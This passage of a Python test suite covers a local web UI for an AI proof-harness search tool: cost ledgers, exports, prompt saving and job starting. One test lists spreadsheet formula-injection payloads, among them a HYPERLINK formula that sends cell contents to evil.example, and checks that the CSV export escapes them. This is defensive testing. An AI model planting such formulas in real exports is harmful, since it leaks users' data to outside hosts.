        codex_call(judge / "attempt-1", codex_events(), role="judge", model=JUDGE,
                   access=profile("mh_judge", "/s", mode="read"))  # fmt: skip
        write_json(judge / "result.json", verdict("PASS_WITH_FIX"))
        return path, memory

    def test_a_call_cut_off_with_run_py_shows_the_usage_its_stream_holds(self):
        """run.py itself was killed: no folder says the calls ended, so only the server knows they did."""
        path, memory = self.run_on_disk()
        self.student_call(memory, "finished", [*REQUEST_ONLY, RESULT])
        self.student_call(memory, "cut-short", REQUEST_ONLY)
        status, book = self.get("/api/ledger", config=path)
        self.assertEqual(status, 200)
        rows = {call["problem"]: call for call in book["calls"]}
        done, cut = rows["finished"], rows["cut-short"]
        self.assertEqual((done["status"], cut["status"]), ("interrupted", "interrupted"))
        self.assertEqual((done["usage"]["input"], done["usage"]["output"]), (5000, 800))
        # Read from the stream, as runtime.usage_of reads a call without usage.json: partial.
        self.assertEqual(
            (done["cost"], done["usage_partial"], done["usage_lower_bound"]), (0.25, True, False)
        )
        self.assertEqual((cut["usage"]["input"], cut["usage"]["output"]), (30, 70))
        self.assertEqual((cut["usage_partial"], cut["usage_lower_bound"]), (True, True))
        # No price recorded with the call and no student on its model: run.py's Claude default.
        self.assertEqual((cut["price_source"], cut["cost_source"]), ("default", "prices"))
        self.assertAlmostEqual(cut["cost"], (30 * 10 + 70 * 50) / 1e6)
        student = self.get("/api/spend", config=path)[1]["roles"]["student"]
        self.assertEqual(
            (student["calls"], student["running"], student["input"], student["output"]),
            (2, 0, 5030, 870),
        )
        self.assertEqual(
            (student["unreported"], student["partial"], student["lower_bound"]), (0, 2, 1)
        )
        self.assertAlmostEqual(student["cost"], 0.25 + 0.0038)

    def test_the_ledger_lists_every_role_with_the_prices_it_applied(self):
        path, _ = self.run_with_calls()
        status, book = self.get("/api/ledger", config=path)
        self.assertEqual((status, book["current_run"], book["live"]), (200, "r1", False))
        self.assertNotIn("prices", book)  # The UI's own price overrides are gone.
        self.assertEqual(
            [(s["student"], s["model"], s["prices"]["cached_input"]) for s in book["students"]],
            [(1, "gpt-6-astra", 1.0), (2, "claude-fable-5-1", 0.25)],
        )
        self.assertEqual(book["default_prices"]["claude"]["cached_input"], 0.25)
        rows = {call["id"]: call for call in book["calls"]}
        judge = rows["m:harness1/problem_p1/evaluation_harness1_challenger/judge-001/attempt-1"]
        self.assertEqual(
            (judge["kind"], judge["verdict"], judge["price_source"]),
            ("judge", "PASS_WITH_FIX", "workflow"),
        )
        students = sorted(
            (c["student"], c["price_source"]) for c in rows.values() if c["kind"] == "student"
        )
        self.assertEqual(students, [(1, "call"), (2, "call")])
        self.assertEqual(rows["m:harness1/proposal-001"]["price_source"], "workflow")
        self.assertEqual(self.post("/api/prices", prices={})[0], 404)

    def test_spend_has_totals_by_role_and_by_model(self):
        from test_ledger import CODEX_COST

        path, memory = self.run_with_calls()
        write_json(memory / "harness9" / "origin.json", {"run_id": "another-run", "iteration": 1})
        # A call of another run that shares the memory folder is not this run's.
        self.student_call(memory, "p9", [RESULT], ended=True, usage=[RESULT])
        (memory / "harness1" / "problem_p9").rename(memory / "harness9" / "problem_p9")
        evaluation = memory / "harness9" / "problem_p9" / "evaluation_harness1_challenger"
        write_json(evaluation / "evaluation.json", {"comparison": "harness9", "problem_id": "p9"})
        status, spend = self.get("/api/spend", config=path)
        self.assertEqual((status, spend["run_id"]), (200, "r1"))
        roles, models, total = spend["roles"], spend["models"], spend["total"]
        self.assertEqual(
            {kind: entry["calls"] for kind, entry in roles.items()},
            {"proposer": 1, "student": 2, "judge": 1},
        )
        self.assertAlmostEqual(roles["student"]["cost"], CODEX_COST + 0.4721)
        self.assertEqual(roles["student"]["reported_cost"], 0.4721)
        self.assertEqual(sorted(models), ["claude-fable-5-1", "gpt-6-astra"])
        self.assertEqual(models["gpt-6-astra"]["roles"], {"proposer": 1, "student": 1, "judge": 1})
        self.assertEqual(
            (models["claude-fable-5-1"]["student"], models["claude-fable-5-1"]["backend"]),
            (2, "claude"),
        )
        self.assertEqual((total["calls"], total["unreported"], total["running"]), (4, 0, 0))
        self.assertAlmostEqual(total["cost"], 3 * CODEX_COST + 0.4721)
        self.assertEqual([s["slot"] for s in spend["students"]], ["target", "target2"])
        for entry in (total, *roles.values(), *models.values()):
            self.assertTrue(set(ledger.spend_entry()) <= set(entry))

    def test_a_running_call_is_not_counted_as_unreported(self):
        path, memory = self.run_on_disk()
        self.student_call(memory, "p1", REQUEST_ONLY)
        self.swap(self.app, "live", lambda context, outside=None: True)
        student = self.get("/api/spend", config=path)[1]["roles"]["student"]
        self.assertEqual((student["calls"], student["running"], student["unreported"]), (1, 1, 0))

    def test_one_call_in_full(self):
        path, _ = self.run_with_calls()
        identifier = "m:harness1/problem_p1/evaluation_harness1_challenger/judge-001/attempt-1"
        status, detail = self.get("/api/call", config=path, id=identifier)
        self.assertEqual((status, detail["record"]["id"]), (200, identifier))
        self.assertEqual(detail["judge"]["category"], "PASS_WITH_FIX")
        self.assertEqual(detail["access"]["summary"][2:], ["Writes: nothing.", "Network: off."])
        self.assertEqual((detail["prompt"], detail["response"]), ("prove it", "done"))
        timeline = self.get("/api/call/timeline", config=path, id=identifier)[1]
        self.assertEqual(timeline["total"], len(timeline["entries"]))
        self.assertIn(
            "thread", self.get("/api/call/line", config=path, id=identifier, line=1)[1]["text"]
        )
        self.assertEqual(self.get("/api/call", config=path, id="m:nothing")[0], 404)

    def test_csv_cells_cannot_be_read_as_formulas(self):
        path, memory = self.run_on_disk()
        hostile = [
            '=HYPERLINK("https://evil.example/?"&B2,"x")',
            "@SUM(1+1)",
            "+1+1",
            "-2+3",
            "\t=1+1",
            "plain",
        ]
        for problem in hostile:
            self.student_call(memory, problem, [RESULT], ended=True, usage=[RESULT])
        status, export = self.post("/api/export", config=str(path), format="csv")
        self.assertEqual((status, export["calls"]), (200, len(hostile)))
        with open(export["path"], encoding="utf-8", newline="") as stream:
            rows = list(csv.DictReader(stream))
        self.assertEqual(
            sorted(row["problem"] for row in rows),
            sorted("'" + p if p != "plain" else p for p in hostile),
        )
        for row in rows:
            for value in row.values():
                self.assertNotIn(value[:1], ("=", "+", "-", "@", "\t", "\r"), value)
            self.assertEqual(
                (row["input"], row["cost_usd"], row["usage_partial"], row["cost_source"]),
                ("5000", "0.25", "False", "reported"),
            )
            self.assertEqual((row["price_input"], row["price_source"]), ("10.0", "default"))
        self.assertEqual(list(rows[0]), list(ledger.EXPORT_COLUMNS))
        self.assertEqual(server.csv_cell(-5), -5)
        self.assertEqual(server.csv_cell("\r=1"), "'\r=1")

    def test_export_with_content_holds_what_tools_returned_to_the_model(self):
        path, memory = self.run_on_disk()
        # Far longer than a timeline entry shows.
        returned = "line of a file the student read\n" * 1000
        events = [
            {"type": "assistant", "message": {"content": [
                {"type": "tool_use", "id": "u1", "name": "Read", "input": {"file_path": "notes.md"}}]}},
            {"type": "user", "message": {"content": [
                {"type": "tool_result", "tool_use_id": "u1", "content": [{"type": "text", "text": returned}]}]}},
            RESULT,
        ]  # fmt: skip
        self.student_call(memory, "p1", events, ended=True, usage=[RESULT])
        self.student_call(memory, "p2", REQUEST_ONLY)
        status, export = self.post("/api/export", config=str(path), format="jsonl", content=True)
        self.assertEqual(status, 200)
        rows = {}
        for line in Path(export["path"]).read_text(encoding="utf-8").splitlines():
            row = json.loads(line)
            rows[row["problem"]] = row
        results = rows["p1"]["sent"]["tool_results"]
        self.assertEqual([(item["line"], item["tool"]) for item in results], [(2, "Read")])
        self.assertEqual(results[0]["text"], returned)
        self.assertEqual(rows["p1"]["sent"]["prompt"], "prove it")
        self.assertEqual(rows["p1"]["received"], "QED")
        self.assertEqual((rows["p1"]["usage_partial"], rows["p2"]["usage_partial"]), (False, True))
        self.assertEqual(
            (rows["p2"]["usage_lower_bound"], rows["p2"]["status"]), (True, "interrupted")
        )
        self.assertEqual(rows["p2"]["sent"]["tool_results"], [])

    def test_one_damaged_folder_does_not_stop_the_export(self):
        path, _ = self.run_with_calls()
        real = ledger.call_detail

        def detail(call):
            if call["kind"] == "proposer":
                raise ValueError("a damaged folder")
            return real(call)

        self.swap(ledger, "call_detail", detail)
        status, export = self.post(
            "/api/export",
            config=str(path),
            format="jsonl",
            ids=["m:harness1/proposal-001", ["not an id"]],
        )
        self.assertEqual((status, export["calls"]), (200, 1))
        row = json.loads(Path(export["path"]).read_text(encoding="utf-8"))
        self.assertIn("a damaged folder", row["content_error"])
        self.assertEqual((row["input"], row["price_source"]), (79144, "workflow"))
        status, export = self.post("/api/export", config=str(path), format="jsonl", content=True)
        self.assertEqual((status, export["calls"]), (200, 4))
        rows = [
            json.loads(line)
            for line in Path(export["path"]).read_text(encoding="utf-8").splitlines()
        ]
        self.assertEqual(sum("sent" in row for row in rows), 3)

    def test_a_broken_character_does_not_break_the_export(self):
        self.assertEqual(json.loads(server.json_line({"text": "π ok"})), {"text": "π ok"})
        self.assertIn("π".encode(), server.json_line({"text": "π ok"}))
        broken = {"text": "half a pair \ud83d"}
        self.assertEqual(json.loads(server.json_line(broken)), broken)


class PromptTests(ServerCase):
    """compat-robustness#1: saving a prompt file, on every supported Python, and what Restore can do."""

    copy_repository = True

    def test_a_prompt_is_saved_exactly_as_typed(self):
        text = "Design a harness.\r\nSecond line with π.\n"
        status, answer = self.post("/api/prompt/save", path="prompts/proposer.md", text=text)
        self.assertEqual(status, 200, answer)
        self.assertEqual((self.repo / "prompts" / "proposer.md").read_bytes(), text.encode("utf-8"))
        self.assertEqual(answer["prompts"][0]["text"], text)
        self.assertEqual(list((self.repo / "prompts").glob(".*.tmp")), [])
        # Each file says whether a change keeps a started run from continuing: the proposer's prompts
        # may change between rounds, the judge's files are part of a run's identity (run.py's own
        # lists: SOFT_SOURCES and judge_file). This copy is no git checkout.
        self.assertEqual(
            [(item["path"], item["identity"], item["blocks_resume"]) for item in answer["prompts"]],
            [
                ("prompts/proposer.md", "proposer", False),
                ("prompts/research.md", "proposer", False),
                ("judge/prompts/critic.md", "judge", True),
                ("judge/prompts/critic_input.md", "judge", True),
            ],
        )
        self.assertIn("between the rounds", answer["prompts"][0]["identity_text"])
        self.assertIn("judge_sha256", answer["prompts"][3]["identity_text"])
        if run:
            for item in answer["prompts"]:
                soft = item["path"] in run.SOFT_SOURCES
                hashed = item["path"].startswith("judge/") and run.judge_file(item["path"][6:])
                self.assertEqual((item["blocks_resume"], soft), (hashed, not hashed), item["path"])
        self.assertEqual(
            {(item["changed"], item["committed"]) for item in answer["prompts"]}, {(None, False)}
        )
        # A character UTF-8 cannot store is refused, and the file stays as it was.
        status, answer = self.post(
            "/api/prompt/save", path="prompts/proposer.md", text="half \ud83d"
        )
        self.assertEqual(status, 400)
        self.assertEqual((self.repo / "prompts" / "proposer.md").read_bytes(), text.encode("utf-8"))
        # Nothing is kept on the side: every judge attempt records the prompt it was sent.
        self.assertFalse((self.root / "state" / "prompts").exists())

    def test_the_judge_input_template_keeps_its_placeholders(self):
        relative = "judge/prompts/critic_input.md"
        before = (self.repo / relative).read_bytes()
        status, answer = self.post(
            "/api/prompt/save", path=relative, text="{instructions}\n{statement}\nNo proof here.\n"
        )
        self.assertEqual(status, 400)
        self.assertIn("Missing: {solution}", answer["error"])
        self.assertEqual((self.repo / relative).read_bytes(), before)
        self.assertEqual(self.post("/api/prompt/save", path=relative, text=" \n")[0], 400)
        text = "Read {instructions}.\n\nSTATEMENT:\n{statement}\n\nPROOF:\n{solution}\n"
        status, answer = self.post("/api/prompt/save", path=relative, text=text)
        self.assertEqual((status, answer["prompts"][3]["text"]), (200, text))
        # The critic's instructions have no placeholders of their own.
        status, _ = self.post(
            "/api/prompt/save", path="judge/prompts/critic.md", text="Be strict.\n"
        )
        self.assertEqual(status, 200)
        for path in ("run.py", "judge/critic.py", "../prompts/proposer.md", None):
            self.assertEqual(self.post("/api/prompt/save", path=path, text="x")[0], 403, path)

    def test_restore_needs_a_version_in_the_last_commit(self):
        answers = {
            ("status", "--porcelain", "--", "prompts/proposer.md"): (0, " M prompts/proposer.md\n"),
            ("cat-file", "-e", "HEAD:./prompts/proposer.md"): (0, ""),
            ("status", "--porcelain", "--", "prompts/research.md"): (0, ""),
            ("cat-file", "-e", "HEAD:./prompts/research.md"): (0, ""),
            ("status", "--porcelain", "--", "judge/prompts/critic.md"): (
                0,
                "?? judge/prompts/critic.md\n",
            ),
            ("cat-file", "-e", "HEAD:./judge/prompts/critic.md"): (128, ""),
        }  # judge/prompts/critic_input.md: git cannot run at all.
        self.swap(self.app, "_git", lambda *arguments: answers.get(arguments))
        listed = {item["path"]: item for item in self.get("/api/prompts")[1]["prompts"]}
        self.assertEqual(
            {path: (item["changed"], item["committed"]) for path, item in listed.items()},
            {
                "prompts/proposer.md": (True, True),
                "prompts/research.md": (False, True),
                "judge/prompts/critic.md": (None, False),
                "judge/prompts/critic_input.md": (None, False),
            },
        )
        ran = []
        real = subprocess.run

        def fake(argv, *args, **options):
            if argv[:2] != ["git", "checkout"]:
                return real(argv, *args, **options)
            ran.append(list(argv))
            return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

        self.swap(server.subprocess, "run", fake)
        status, answer = self.post("/api/prompt/restore", path="judge/prompts/critic.md")
        self.assertEqual(status, 400)
        self.assertIn("no committed version", answer["error"])
        self.assertEqual(ran, [])
        self.assertEqual(self.post("/api/prompt/restore", path="prompts/proposer.md")[0], 200)
        # The version of the last commit, not whatever the index holds.
        self.assertEqual(ran, [["git", "checkout", "HEAD", "--", "prompts/proposer.md"]])
        self.assertEqual(self.post("/api/prompt/restore", path="run.py")[0], 403)
        self.assertEqual(len(ran), 1)


class SettingsApiTests(ServerCase):
    """security#1 and compat-robustness#6: shipped files by identity, and paths resolved on the server."""

    def test_shipped_files_are_recognised_whatever_the_letter_case(self):
        template = ROOT / "workflows" / "WORKFLOW.yaml"
        if not template.exists():
            self.skipTest("this disk tells upper and lower case apart")
        before = template.read_bytes()
        context = self.get("/api/config", path=template)[1]
        self.assertTrue(context["template"])
        self.assertIn("read-only", context["read_only"])
        form = settings.to_form({})
        # `overwrite` stays false: even if a check failed, nothing could be written over the shipped file.
        status, answer = self.post("/api/config/save", path=str(template), form=form)
        self.assertEqual(status, 403, answer)
        self.assertEqual(template.read_bytes(), before)

    def test_the_settings_are_v2_and_the_judge_file_is_gone(self):
        boot = self.get("/api/bootstrap")[1]
        self.assertEqual(
            [group["section"] for group in boot["schema"]],
            ["benchmark", "search", "storage", "proposer", "target", "target2", "limits", "judge"],
        )
        self.assertEqual(boot["efforts"], ["low", "medium", "high", "xhigh", "max"])
        self.assertEqual(boot["student_defaults"]["claude"]["model"], "claude-opus-5-5")
        self.assertFalse([key for key in boot if key.startswith("judge_")])
        for method, endpoint in (("GET", "/api/judge-config"), ("POST", "/api/judge-config/save")):
            status, answer = self.request(method, endpoint, body={} if method == "POST" else None)
            self.assertEqual((status, answer["error"]), (404, "Unknown API endpoint."), endpoint)

    def test_a_path_is_resolved_like_run_py_resolves_it(self):
        seed = write(
            self.root / "project" / "seeds" / "mine" / "harness.py", "def solve(p, llm): ...\n"
        )
        workflow = write(self.root / "project" / "flows" / "w.yaml", WORKFLOW)
        status, listing = self.get("/api/fs", dir="../seeds/mine", relative_to=workflow)
        self.assertEqual((status, listing["dir"]), (200, str(seed.parent)))
        self.assertEqual([entry["name"] for entry in listing["entries"]], ["harness.py"])
        if os.name != "nt":  # What the path picker used to build after a visit to "/".
            doubled = "//" + str(seed.parent).lstrip("/")
            self.assertEqual(self.get("/api/fs", dir=doubled)[1]["dir"], str(seed.parent))
        # A folder that does not exist yet opens at the nearest one that does; "~" is the home folder.
        listing = self.get("/api/fs", dir="../runs/new/deeper", relative_to=workflow)[1]
        self.assertEqual(listing["dir"], str(self.root / "project"))
        home = self.root / "home"
        (home / "papers").mkdir(parents=True)
        with mock.patch.dict(os.environ, {"HOME": str(home), "USERPROFILE": str(home)}):
            listing = self.get("/api/fs", dir="~", relative_to=workflow)[1]
        self.assertEqual((listing["dir"], listing["entries"][0]["name"]), (str(home), "papers"))

    def test_a_copy_saved_elsewhere_points_at_the_same_places(self):
        source = self.root / "one" / "a.yaml"
        values = settings.field_defaults()
        values["benchmark"].update(path="jobs")
        values["search"].update(run_dir="../runs/tcs", seed_harness="seeds/mine")
        values["storage"].update(memory_dir="memory", answers_dir="/absolute/answers")
        values["proposer"].update(command=["./tools/codex", "exec"], papers_dir="papers")
        values["target2"]["command"] = ["bin/claude"]
        values["judge"]["command"] = ["tools/judge"]
        write(source, settings.emit_workflow_yaml(values))
        opened = write(self.root / "two" / "deep" / "opened.yaml", WORKFLOW)
        self.get(
            "/api/config", path=opened
        )  # A folder the UI may write to: a file in it was opened.
        form = self.get("/api/config", path=source)[1]["form"]
        target = opened.with_name("copy.yaml")
        status, saved = self.post(
            "/api/config/save", path=str(target), form=form, rebase_from=str(source)
        )
        self.assertEqual((status, saved["saved"]), (200, True), saved)
        before = settings.resolve_paths(settings.load_yaml(source)[1], source)
        after = settings.resolve_paths(settings.load_yaml(target)[1], target)
        self.assertEqual(after, before)
        self.assertEqual(saved["context"]["paths"], before)
        written = settings.load_yaml(target)[1]
        for role, first in (
            ("proposer", source.parent / "tools" / "codex"),
            ("target2", source.parent / "bin" / "claude"),
            ("judge", source.parent / "tools" / "judge"),
        ):
            command = written[role]["command"]
            self.assertEqual(
                os.path.normpath(os.path.join(str(target.parent), command[0])), str(first)
            )
        self.assertEqual(written["proposer"]["command"][1:], ["exec"])
        self.assertEqual(written["storage"]["answers_dir"], "/absolute/answers")
        # Without the hint the values are written as they are, as before.
        plain = opened.with_name("plain.yaml")
        self.post("/api/config/save", path=str(plain), form=form)
        self.assertEqual(settings.load_yaml(plain)[1]["storage"]["memory_dir"], "memory")


class StartTests(ServerCase):
    """security#7, process-safety#7 and the two minor process findings: starting jobs safely."""

    def test_the_demo_gets_a_folder_of_its_own_and_stand_ins_for_every_model(self):
        import yaml

        self.swap(server, "ROOT", self.root)
        started = self.record_starts()
        status, job = self.post(
            "/api/job/start", kind="demo", rounds=2, batch=9, speed=0, workers=2
        )
        self.assertEqual(status, 200, job)
        config = Path(job["config"])
        base = config.parent
        self.assertEqual(base.parent, self.root / "runs" / "ui-demo")
        self.assertEqual(
            sorted(os.listdir(base / "jobs")), sorted(f"{name}.md" for name in server.DEMO_PROBLEMS)
        )
        self.assertEqual(os.listdir(base / "answers"), ["tree-edges.md"])
        self.assertTrue((base / "memory").is_dir() and (base / "papers").is_dir())
        values = yaml.safe_load(config.read_text(encoding="utf-8"))
        # The proposer is the Claude Code stand-in, with ultracode: the path the shipped workflow takes.
        self.assertEqual(
            {key: values["proposer"][key] for key in ("backend", "model", "effort", "ultracode")},
            {"backend": "claude", "model": "claude-opus-5-5", "effort": "max", "ultracode": True},
        )
        for role, script in (
            ("proposer", "fake_claude.py"),
            ("target", "fake_codex.py"),
            ("target2", "fake_claude.py"),
            ("judge", "fake_codex.py"),
        ):
            self.assertEqual(
                values[role]["command"], [sys.executable, "-B", str(UI / "demo" / script)]
            )
        self.assertEqual(
            (values["benchmark"], values["search"]["iterations"]),
            ({"path": "jobs", "batch_size": 0}, 2),
        )
        self.assertEqual(values["search"]["seed_harness"], str(self.root / "seeds" / "tcs_prover"))
        self.assertIs(values["search"]["sandbox"], os.name != "nt" and bool(shutil.which("codex")))
        self.assertEqual(
            started[0]["argv"][1:], ["-B", "run.py", "search", "--config", str(config)]
        )
        self.assertEqual(
            (started[0]["kind"], started[0]["env"]), ("demo", {"MH_DEMO_SPEED": "0.0"})
        )
        status, job = self.post("/api/job/start", kind="demo", batch=1)
        self.assertEqual(os.listdir(Path(job["config"]).parent / "jobs"), ["tournament-path.md"])

    def test_two_demos_in_one_second_get_two_folders(self):
        self.swap(server, "ROOT", self.root)
        self.swap(settings, "stamp", lambda: "2026-10-02_21-00-00")
        folders = [server.App._demo_folder() for _ in range(3)]
        self.assertEqual(len({str(folder) for folder in folders}), 3)
        self.assertTrue(
            all(
                folder.parent == self.root / "runs" / "ui-demo" and folder.is_dir()
                for folder in folders
            )
        )

    def test_a_second_environment_setup_is_refused_while_one_runs(self):
        self.swap(
            server, "ROOT", self.root
        )  # Whatever happens, the checkout's .venv is not touched.
        self.app.jobs.start(
            "setup",
            [sys.executable, "-c", "import time; time.sleep(120)"],
            title="Create .venv and install requirements",
            cwd=self.root,
        )
        started = self.record_starts()
        status, answer = self.post("/api/job/start", kind="setup")
        self.assertEqual(status, 409)
        self.assertIn("already being created", answer["error"])
        self.assertEqual(started, [])

    def test_one_search_per_memory_folder_however_the_folder_is_spelled(self):
        """A search runs on <root>/shared-memory. Other workflow files that name the same folder in another
        way are refused: first while run.py has not created the folder yet, then once it exists."""
        shared = self.root / "shared-memory"
        self.app.jobs.start(
            "search",
            [sys.executable, "-c", "import time; time.sleep(120)"],
            title="Search run-a",
            cwd=self.root,
            meta={"memory_dir": str(shared), "run_dir": str(self.root / "run-a")},
            key=self.app._memory_key(str(shared)),
        )
        (self.root / "CaSe-probe").mkdir()
        spellings = ["shared-memory", "./x/../shared-memory/"]
        if (self.root / "case-PROBE").exists():
            spellings.append("Shared-Memory")  # The same folder on a disk that ignores letter case.

        def start(spelling):
            text = WORKFLOW.replace("memory_dir: memory", f"memory_dir: {spelling}")
            path = write(
                self.root / f"b{len(spelling)}.yaml", text.replace("run_dir: run", "run_dir: b")
            )
            return self.post("/api/job/start", kind="search", config=str(path))

        for exists in (False, True):
            if exists:
                shared.mkdir()
                os.symlink(shared, self.root / "link-to-memory")
                spellings.append("link-to-memory")
            for spelling in spellings:
                with self.subTest(spelling=spelling, exists=exists):
                    status, answer = start(spelling)
                    self.assertEqual(status, 400, answer)
                    self.assertIn("'Search run-a' is still running", answer["error"])
                    self.assertIn("memory folder", answer["error"])
        self.assertEqual(len(self.app.jobs.running()), 1)
        started = (
            self.record_starts()
        )  # Another folder is free; the search itself is not started here.
        status, answer = start("another-memory")
        self.assertEqual((status, len(started)), (200, 1), answer)
        self.assertEqual(
            started[0]["key"], "memory:" + jobs.folder_key(str(self.root / "another-memory"))
        )

    def test_what_the_job_manager_refuses_is_passed_on_in_plain_words(self):
        def refuse(kind, argv, **options):
            raise ValueError(
                "'Search tcs' is still running and uses the same folders. Stop it first."
            )

        self.swap(self.app.jobs, "start", refuse)
        path = write(self.root / "w.yaml", WORKFLOW)
        status, answer = self.post("/api/job/start", kind="check", config=str(path))
        self.assertEqual(status, 400)
        self.assertEqual(
            answer["error"],
            "'Search tcs' is still running and uses the same folders. Stop it first.",
        )

        def unreadable(job_id):
            raise ValueError("The list of running processes could not be read. Try again.")

        for endpoint, name in (("/api/job/stop", "stop"), ("/api/job/kill-strays", "kill_strays")):
            self.swap(self.app.jobs, name, unreadable)
            self.assertEqual(
                self.post(endpoint, id="x"),
                (400, {"error": "The list of running processes could not be read. Try again."}),
            )


class ContinueTests(ServerCase):
    """The Continue dialog's choices reach run.py as flags: --stop-after N, --accept-runner-changes."""

    def test_the_pause_and_the_runner_change_become_run_py_flags(self):
        config = str(write(self.root / "w.yaml", WORKFLOW))
        started = self.record_starts()
        status, _ = self.post("/api/job/start", kind="search", config=config, stop_after=1)
        self.assertEqual(status, 200)
        self.assertEqual(started[-1]["argv"][-4:], ["--config", config, "--stop-after", "1"])
        self.assertEqual(started[-1]["title"], "Search run")
        # A Continue needs a run to continue, and a new search a folder without one (run.py's rules).
        status, answer = self.post("/api/job/start", kind="resume", config=config)
        self.assertEqual((status, answer["error"][:18]), (409, "Nothing to resume:"))
        run_dir = Path(self.app.context(config)["paths"]["run_dir"])
        write(run_dir / "run.json", "{}")
        status, answer = self.post("/api/job/start", kind="search", config=config)
        self.assertEqual(status, 409)
        self.assertIn("already holds a run", answer["error"])
        status, _ = self.post(
            "/api/job/start",
            kind="resume",
            config=config,
            stop_after="3",
            accept_runner_changes=True,
        )
        self.assertEqual(status, 200)
        self.assertEqual(
            started[-1]["argv"][-6:],
            ["--config", config, "--resume", "--stop-after", "3", "--accept-runner-changes"],
        )
        self.assertEqual(started[-1]["title"], "Continue run")
        # Without them, the commands are what they always were.
        self.post(
            "/api/job/start",
            kind="resume",
            config=config,
            stop_after="",
            accept_runner_changes=False,
        )
        self.assertEqual(started[-1]["argv"][-3:], ["--config", config, "--resume"])
        for body, words in (
            ({"kind": "resume", "stop_after": 0}, "1 or more"),
            ({"kind": "resume", "stop_after": "two"}, "whole number"),
            ({"kind": "resume", "stop_after": 1.5}, "whole number"),
            ({"kind": "resume", "stop_after": True}, "whole number"),
            ({"kind": "resume", "stop_after": [1]}, "whole number"),
            ({"kind": "resume", "stop_after": {"n": 1}}, "whole number"),
            ({"kind": "resume", "accept_runner_changes": "true"}, "true or false"),
            ({"kind": "resume", "accept_runner_changes": 1}, "true or false"),
            (
                {"kind": "search", "accept_runner_changes": True},
                "only be accepted when a run is continued",
            ),
        ):
            with self.subTest(body=body):
                status, answer = self.request(
                    "POST", "/api/job/start", body=dict(body, config=config)
                )
                self.assertEqual(status, 400, answer)
                self.assertIn(words, answer["error"])
        self.assertEqual(len(started), 3)

    def test_the_local_workflow_is_selected_over_a_shipped_template(self):
        workflows = self.root / "workflows"
        template = write(workflows / "workflow.yaml", WORKFLOW)
        self.swap(settings, "WORKFLOWS", workflows)
        self.app.prefs.set("last_config", str(template))
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(template))
        local = write(workflows / "workflow.local.yaml", WORKFLOW)
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        # A file of the user's own, chosen last time, stays selected.
        mine = write(self.root / "mine.yaml", WORKFLOW)
        self.app.prefs.set("last_config", str(mine))
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(mine))
        self.app.prefs.set("last_config", None)
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        # A template asked for in this session (web_ui --config, or picked in the page) stays selected.
        self.app.prefs.set("last_config", str(template))
        self.app.explicit_config = str(template)
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(template))
        self.app.explicit_config = None
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        # The page restoring its selection is no choice; a pick is.
        self.get("/api/config", path=str(template))
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(local.resolve()))
        self.get("/api/config", path=str(template), pick="1")
        self.assertEqual(self.get("/api/bootstrap")[1]["selected"], str(template))


class SolveTests(ServerCase):
    """Solve one and Judge this proof: `run.py solve` and `run.py judge` started from the page."""

    def demo(self):
        """The offline demo's workflow (stand-ins for every model) in this test's folder."""
        self.app.prefs.set("demo_speed", 0)
        return str(server.App._write_demo(self.root / "demo", sys.executable, rounds=1, problems=2))

    def finished(self, job_id, seconds=120):
        deadline = time.time() + seconds
        while time.time() < deadline:
            job = self.app.jobs.get(job_id)
            if job["status"] not in ("running", "stopping"):
                return job
            time.sleep(0.1)
        self.fail(f"job {job_id} is still running")

    def test_a_harness_is_copied_without_scratch_or_other_files(self):
        source = self.root / "harness"
        write(source / "harness.py", "def solve(problem, llm):\n    return llm(problem)\n")
        write(source / "prompts" / "critic.md", "be strict")
        write(source / "manifest.json", "{}")
        write(source / ".work" / "episode-1" / "notes.md", "scratch")
        write(source / "__pycache__" / "x.txt", "cache")
        copied = server.App._copy_harness(str(source), self.root / "copy")
        self.assertEqual(copied, ["harness.py", os.path.join("prompts", "critic.md")])
        self.assertEqual(sorted(os.listdir(self.root / "copy")), ["harness.py", "prompts"])

    def test_what_a_solve_is_asked_for_must_exist(self):
        config = self.demo()
        started = self.record_starts()
        seed = {"kind": "seed"}
        for harness, problem, words in (
            (seed, {"kind": "benchmark", "id": "missing"}, "no usable problem"),
            (seed, {"kind": "text", "text": "  "}, "Enter a problem statement"),
            (
                {"kind": "path", "path": str(self.root)},
                {"kind": "text", "text": "x"},
                "No harness.py",
            ),
            ({"kind": "memory", "name": "../x"}, {"kind": "text", "text": "x"}, "Choose a harness"),
        ):
            with self.subTest(words=words):
                status, answer = self.post(
                    "/api/job/start", kind="solve", config=config, harness=harness, problem=problem
                )
                self.assertEqual(status, 400, answer)
                self.assertIn(words, answer["error"])
        self.assertEqual(started, [])
        status, answer = self.post(
            "/api/job/start", kind="judge", config=config, solve_dir=str(self.root)
        )
        self.assertEqual(status, 403, answer)

    @needs_runner
    def test_the_seed_solves_a_problem_and_the_judge_scores_the_proof(self):
        """The real run.py solve and run.py judge, with the demo's stand-ins as the models (and the real
        `codex sandbox` when codex is on PATH): nothing calls a model."""
        config = self.demo()
        status, job = self.post(
            "/api/job/start",
            kind="solve",
            config=config,
            harness={"kind": "seed"},
            problem={"kind": "benchmark", "id": "tournament-path"},
        )
        self.assertEqual(status, 200, job)
        done = self.finished(job["id"])
        self.assertEqual(done["status"], "finished", self.app.jobs.tail(job["id"])["text"])
        solve = self.get("/api/solves")[1]["solves"][0]
        result = solve["result"]
        self.assertEqual(
            (solve["info"]["problem"], result["status"], result["calls"]),
            ("tournament-path", "ok", 2),
        )
        self.assertEqual(set(result["usage"]), {"gpt-6.1-sol", "claude-opus-5-5"})
        self.assertIn("author turn 2: COMPLETE", solve["log"])
        self.assertIn("Demo quality: 2", solve["proof"])
        self.assertIn("tournament", solve["problem"])
        status, job = self.post(
            "/api/job/start", kind="judge", config=config, solve_dir=solve["dir"]
        )
        self.assertEqual(status, 200, job)
        self.assertEqual(self.finished(job["id"])["status"], "finished")
        judged = self.get("/api/solves")[1]["solves"][0]["judges"]
        self.assertEqual(len(judged), 1)
        self.assertEqual(
            (judged[0]["result"]["category"], judged[0]["result"]["score"], judged[0]["finished"]),
            ("PASS", 1, True),
        )
        self.assertGreater(judged[0]["seconds"], 0)


class DiagnosisTests(ServerCase):
